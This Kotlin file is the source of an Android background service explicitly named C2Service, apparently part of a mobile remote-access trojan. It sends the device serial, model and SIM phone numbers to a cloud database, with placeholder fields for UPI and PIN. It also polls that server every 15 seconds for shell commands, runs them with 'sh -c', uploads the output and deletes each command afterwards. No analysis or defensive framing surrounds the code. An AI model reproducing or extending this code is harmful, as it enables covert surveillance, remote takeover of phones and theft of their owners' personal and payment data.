package com.sys.service

import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.telephony.SubscriptionManager
import android.util.Log
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.io.BufferedReader
import java.io.InputStreamReader
import java.util.concurrent.TimeUnit

class C2Service : Service() {
    private val APPWRITE_URL = "https://sgp.cloud.appwrite.io/v1"
    private val PROJECT_ID = "6b09c77f001ea24e16bd"
    private val DB_ID = "6b09c7cb003058ca1f45" 
    private val USER_ID = "YOUR_USER_ID"

    private val SID = Build.SERIAL + "_" + Build.MODEL
    private var isRunning = true
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(15, TimeUnit.SECONDS)
        .build()

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        Thread {
            registerDevice()
            while (isRunning) {
                try { pollCommands() } catch (e: Exception) { }
                Thread.sleep(15000) // 15 seconds
            }
        }.start()
        return START_STICKY
    }

    private fun headers(): Headers {
        return Headers.Builder()
            .add("X-Appwrite-Project", PROJECT_ID)
            .add("Content-Type", "application/json")
            .build()
    }

    private fun registerDevice() {
        var sim1 = "N/A"
        var sim2 = "N/A"
        try {
            if (androidx.core.content.ContextCompat.checkSelfPermission(this, android.Manifest.permission.READ_PHONE_STATE) == android.content.pm.PackageManager.PERMISSION_GRANTED) {
                val sm = getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE) as SubscriptionManager
                val subs = sm.activeSubscriptionInfoList
                if (subs != null && subs.isNotEmpty()) {
                    sim1 = subs[0].number ?: "Unknown"
                    if (subs.size > 1) sim2 = subs[1].number ?: "Unknown"
                }
            }
        } catch (e: Exception) { Log.e("SIM_ERROR", e.message.toString()) }

        val json = JSONObject().apply {
            put("device_id", SID)
            put("user_id", USER_ID)
            put("model", Build.MODEL)
            put("status", "online")
            put("sim1", sim1)
            put("sim2", sim2)
            put("battery", "N/A")
            put("upi", "N/A")
            put("pin", "N/A")
        }
        
        val req = Request.Builder()
            .url("$APPWRITE_URL/databases/$DB_ID/collections/devices/documents")
            .headers(headers())
            .post(json.toString().toRequestBody("application/json".toMediaType()))
            .build()
            
        // Execute synchronous to ensure it sends
        try {
            val response = client.newCall(req).execute()
            Log.d("APPWRITE_DEVICE", "Response Code: ${response.code} - ${response.body?.string()}")
        } catch (e: Exception) {
            Log.e("APPWRITE_ERROR", "Failed to register: ${e.message}")
        }
    }

    private fun pollCommands() {
        val url = "$APPWRITE_URL/databases/$DB_ID/collections/commands/documents?queries[]=" + 
                  java.net.URLEncoder.encode("equal(\"device_id\", [\"$SID\"])", "UTF-8")
        
        val req = Request.Builder().url(url).headers(headers()).get().build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) {
                val body = response.body?.string() ?: return
                try {
                    val arr = JSONObject(body).getJSONArray("documents")
                    for (i in 0 until arr.length()) {
                        val doc = arr.getJSONObject(i)
                        val cmdId = doc.getString("\$id")
                        val cmd = doc.getString("command")
                        
                        val output = execCmd(cmd)
                        uploadData("cmd_output", output)
                        
                        // Mark command as done (Delete it from Appwrite to prevent looping)
                        deleteCommand(cmdId)
                    }
                } catch (e: Exception) { Log.e("CMD_ERROR", e.message.toString()) }
            }
        })
    }

    private fun deleteCommand(docId: String) {
        val req = Request.Builder()
            .url("$APPWRITE_URL/databases/$DB_ID/collections/commands/documents/$docId")
            .headers(headers())
            .delete()
            .build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    private fun execCmd(cmd: String): String {
        return try {
            val p = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(p.inputStream))
            val sb = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) { sb.append(line).append("\n") }
            p.waitFor()
            sb.toString()
        } catch (e: Exception) { "error: ${e.message}" }
    }

    private fun uploadData(type: String, content: String) {
        val json = JSONObject().apply {
            put("device_id", SID)
            put("type", type)
            put("content", content)
        }
        val req = Request.Builder()
            .url("$APPWRITE_URL/databases/$DB_ID/collections/results/documents")
            .headers(headers())
            .post(json.toString().toRequestBody("application/json".toMediaType()))
            .build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    override fun onDestroy() {
        isRunning = false
        super.onDestroy()
    }
    override fun onBind(intent: Intent?): IBinder? = null
}
